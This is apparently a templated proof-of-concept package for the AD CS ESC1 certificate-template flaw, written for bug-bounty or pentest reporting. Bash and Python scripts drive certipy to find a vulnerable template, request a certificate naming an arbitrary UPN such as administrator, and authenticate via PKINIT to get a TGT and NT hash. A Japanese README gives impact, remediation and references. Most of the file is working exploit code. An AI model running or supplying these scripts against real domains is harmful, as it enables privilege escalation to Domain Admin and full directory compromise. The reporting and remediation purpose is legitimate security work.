---
type: adcs_esc1
---

# ADCS ESC1 PoC Template

## poc.sh

```bash
#!/usr/bin/env bash
# {TITLE}
# Generated: {TIMESTAMP}
# Vulnerability: ADCS ESC1 — arbitrary SAN on certificate template "{TEMPLATE}"
set -euo pipefail

DC_IP="{DC_IP}"
DOMAIN="{DOMAIN}"
CA_NAME="{CA_NAME}"
TEMPLATE="{TEMPLATE}"
LOW_USER="{LOW_PRIV_USER}"
LOW_PASS="{LOW_PRIV_PASSWORD_REDACTED}"
TARGET_UPN="${TARGET_UPN:-administrator@${DOMAIN}}"

echo "=== Step 1: Confirm vulnerable template ==="
certipy find -u "${LOW_USER}@${DOMAIN}" -p "${LOW_PASS}" \
  -dc-ip "${DC_IP}" -vulnerable -enabled \
  -text -output /tmp/certipy_find

echo "=== Step 2: Request certificate with arbitrary UPN in SAN ==="
certipy req -u "${LOW_USER}@${DOMAIN}" -p "${LOW_PASS}" \
  -ca "${CA_NAME}" -template "${TEMPLATE}" \
  -upn "${TARGET_UPN}" \
  -dc-ip "${DC_IP}"

PFX="$(echo "${TARGET_UPN%@*}.pfx")"
test -f "${PFX}" || { echo "[FAIL] pfx not generated"; exit 1; }

echo "=== Step 3: Authenticate via PKINIT and obtain TGT/NT hash ==="
certipy auth -pfx "${PFX}" -dc-ip "${DC_IP}"

echo "=== Verification ==="
echo "Check above for 'Got TGT' and 'Got NT hash for {TARGET_UPN}'."
```

## poc.py

```python
#!/usr/bin/env python3
"""
{TITLE}
Generated: {TIMESTAMP}

Drives certipy find/req/auth for ESC1.
"""
import re
import subprocess
import sys
from pathlib import Path

DC_IP = "{DC_IP}"
DOMAIN = "{DOMAIN}"
CA_NAME = "{CA_NAME}"
TEMPLATE = "{TEMPLATE}"
LOW_USER = "{LOW_PRIV_USER}"
LOW_PASS = "{LOW_PRIV_PASSWORD_REDACTED}"
TARGET_UPN = "{TARGET_UPN}"


def run(cmd):
    return subprocess.run(cmd, capture_output=True, text=True)


def main():
    find = run([
        "certipy", "find", "-u", f"{LOW_USER}@{DOMAIN}", "-p", LOW_PASS,
        "-dc-ip", DC_IP, "-vulnerable", "-enabled",
    ])
    if "ESC1" not in find.stdout:
        print("[REFUTED] No ESC1 templates currently advertised")
        print(find.stdout)
        return 1

    req = run([
        "certipy", "req", "-u", f"{LOW_USER}@{DOMAIN}", "-p", LOW_PASS,
        "-ca", CA_NAME, "-template", TEMPLATE,
        "-upn", TARGET_UPN, "-dc-ip", DC_IP,
    ])
    pfx = Path(f"{TARGET_UPN.split('@')[0]}.pfx")
    if not pfx.exists():
        print("[FAIL] pfx not generated")
        print(req.stdout)
        return 2

    auth = run(["certipy", "auth", "-pfx", str(pfx), "-dc-ip", DC_IP])
    if "Got TGT" in auth.stdout and re.search(r"Got hash for", auth.stdout):
        print(f"[VULNERABLE] PKINIT succeeded for {TARGET_UPN}")
        # Redact hash for the report
        for line in auth.stdout.splitlines():
            if "Got hash for" in line:
                line = re.sub(r"([0-9a-f]{32})", lambda m: m.group(1)[:4] + "***", line, flags=re.I)
            print(line)
        return 0
    print("[INCONCLUSIVE] PKINIT did not return a TGT/hash")
    print(auth.stdout)
    return 3


if __name__ == "__main__":
    sys.exit(main())
```

## burp.xml

ADCS は LDAP/RPC/HTTPS の混合プロトコル — Burp の対象外。
`evidence/certipy_*.txt` を添付。

## README.md

```markdown
# {TITLE}

## Summary
証明書テンプレート `{TEMPLATE}` が ESC1 (subjectAltName を要求者が指定可能、
clientAuth EKU、低特権 enroll 権限) を満たしているため、低特権ドメインユーザが
任意の UPN (Domain Admin など) で証明書を発行し、PKINIT で認証して NT ハッシュを
取得できる。

## Severity
CRITICAL (Domain Admin への昇格経路)

## Affected
- Domain: {DOMAIN}
- CA: {CA_NAME}
- Template: {TEMPLATE}
- Demonstrated SAN: {TARGET_UPN}

## Reproduction
1. 任意ドメインユーザ ({LOW_PRIV_USER}) の認証情報で `bash poc.sh`
2. certipy find が ESC1 を報告すること
3. certipy req が `{TARGET_UPN}.pfx` を生成
4. certipy auth が `Got TGT` および `Got hash for {TARGET_UPN}` を表示

## Evidence
- `evidence/certipy_find.txt` — 脆弱テンプレート列挙
- `evidence/{TARGET_UPN}.pfx` — 発行された証明書 (Bug Bounty 提出時は redact)
- `evidence/certipy_auth.txt` — PKINIT 結果 (NT hash redacted)

## Impact
- 任意ドメインユーザへの偽装、AD 完全侵害
- DCSync によるパスワードハッシュ全件抽出
- KRBTGT ハッシュ取得後の Golden Ticket

## Remediation
1. テンプレート `{TEMPLATE}` の **"Enrollee supplies subject"** を無効化
2. **"CA certificate manager approval"** を有効化 (発行に承認必須)
3. 低特権グループ (Domain Users / Authenticated Users) からの **enrollment 権限剥奪**
4. CA で **EDITF_ATTRIBUTESUBJECTALTNAME2** を無効化 (`certutil -setreg policy\EditFlags`)
5. `Schannel` 経由の認証用に Strong Mapping (KB5014754) を強制

## References
- "Certified Pre-Owned" (SpecterOps) — ESC1 〜 ESC11 の原典
- KB5014754 (Certificate-based authentication changes)
- ATT&CK: T1649
```
